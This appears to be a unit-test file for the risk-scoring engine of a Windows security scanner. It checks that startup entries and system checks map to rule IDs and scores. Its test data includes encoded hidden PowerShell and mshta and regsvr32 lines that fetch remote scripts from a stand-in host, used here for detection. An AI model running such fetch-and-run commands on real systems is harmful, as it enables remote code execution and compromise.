using Nirapotta.Core.Autoruns;
using Nirapotta.Core.Checks;
using Nirapotta.Core.Rules;

namespace Nirapotta.Core.Tests;

public class RiskEngineTests
{
    private static readonly RuleSet Rules = RuleSet.LoadEmbedded();
    private readonly RiskEngine _engine = new(Rules);

    private static AutorunEntry Entry(AutorunLocation loc, string command, bool exists = true)
    {
        var p = CommandLine.Parse(command);
        return new AutorunEntry(loc, "test", command, p.Image, p.Arguments, exists, p.UnquotedSpace);
    }

    [Fact]
    public void EmbeddedRulesLoad()
    {
        Assert.Equal("windows", Rules.Platform);
        Assert.True(Rules.Rules.Count >= 20);
    }

    [Fact]
    public void CleanComputerScores100()
    {
        var a = _engine.Assess(
            [CheckResult.Of("firewall", CheckStatus.Pass), CheckResult.Of("defender", CheckStatus.Pass)],
            [Entry(AutorunLocation.RunKey, @"""C:\Program Files\Microsoft OneDrive\OneDrive.exe"" /background")]);
        Assert.Equal(100, a.Score);
        Assert.Empty(a.Findings);
    }

    [Theory]
    [InlineData(@"C:\Users\rina\AppData\Local\Temp\upd.exe", "WIN-001")]
    [InlineData(@"""C:\Users\rina\Downloads\scholarship_form.exe""", "WIN-001")]
    [InlineData(@"powershell.exe -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA==", "WIN-003")]
    [InlineData(@"C:\Windows\System32\mshta.exe https://evil.example/a.hta", "WIN-004")]
    [InlineData(@"regsvr32.exe /s /u /i:https://evil.example/x.sct scrobj.dll", "WIN-004")]
    [InlineData(@"wscript.exe C:\Users\rina\AppData\Roaming\run.vbs", "WIN-005")]
    public void SuspiciousStartupEntries(string command, string rule)
    {
        var a = _engine.Assess([], [Entry(AutorunLocation.RunKey, command)]);
        Assert.Equal(rule, Assert.Single(a.Findings).RuleId);
    }

    [Fact]
    public void ServiceFromUserFolderIsHigh()
    {
        var a = _engine.Assess([], [Entry(AutorunLocation.Service, @"C:\Users\rina\AppData\Roaming\svc\host.exe")]);
        Assert.Equal("WIN-002", Assert.Single(a.Findings).RuleId);
        Assert.Equal(Rules.Scoring.CapWhenHigh, a.Score);
    }

    [Fact]
    public void UserAppInAppDataRunKeyIsNotFlagged()
    {
        // Teams, Discord, Zoom and friends install per-user into AppData and start from Run: normal.
        var a = _engine.Assess([], [Entry(AutorunLocation.RunKey, @"C:\Users\rina\AppData\Local\Discord\Update.exe --processStart Discord.exe")]);
        Assert.Empty(a.Findings);
    }

    [Fact]
    public void MissingImageIsLow()
    {
        var a = _engine.Assess([], [Entry(AutorunLocation.RunKey, @"""C:\Program Files\Old\old.exe""", exists: false)]);
        Assert.Equal("WIN-006", Assert.Single(a.Findings).RuleId);
        Assert.Equal(97, a.Score);
    }

    [Fact]
    public void UnquotedServicePathIsMedium()
    {
        var a = _engine.Assess([], [Entry(AutorunLocation.Service, @"C:\Program Files\Vendor App\svc.exe -k")]);
        Assert.Equal("WIN-007", Assert.Single(a.Findings).RuleId);
    }

    [Fact]
    public void ChecksMapToRules()
    {
        var a = _engine.Assess(
            [CheckResult.Of("antivirus", CheckStatus.Fail), CheckResult.Of("firewall", CheckStatus.Warning), CheckResult.Of("uac", CheckStatus.Pass)],
            []);
        Assert.Equal(["WIN-101", "WIN-105"], a.Findings.Select(f => f.RuleId));
        Assert.Equal(Rules.Scoring.CapWhenCritical, a.Score);
        Assert.Equal("antivirus", a.Findings[0].CheckId);
    }

    [Fact]
    public void RepeatedFindingsAreCappedPerRule()
    {
        var entries = Enumerable.Range(0, 10).Select(i => Entry(AutorunLocation.RunKey, $@"""C:\Program Files\Gone{i}\a.exe""", exists: false)).ToList();
        var a = _engine.Assess([], entries);
        Assert.Equal(10, a.Findings.Count);
        Assert.Equal(91, a.Score); // 100 − 3 × low(3)
    }
}
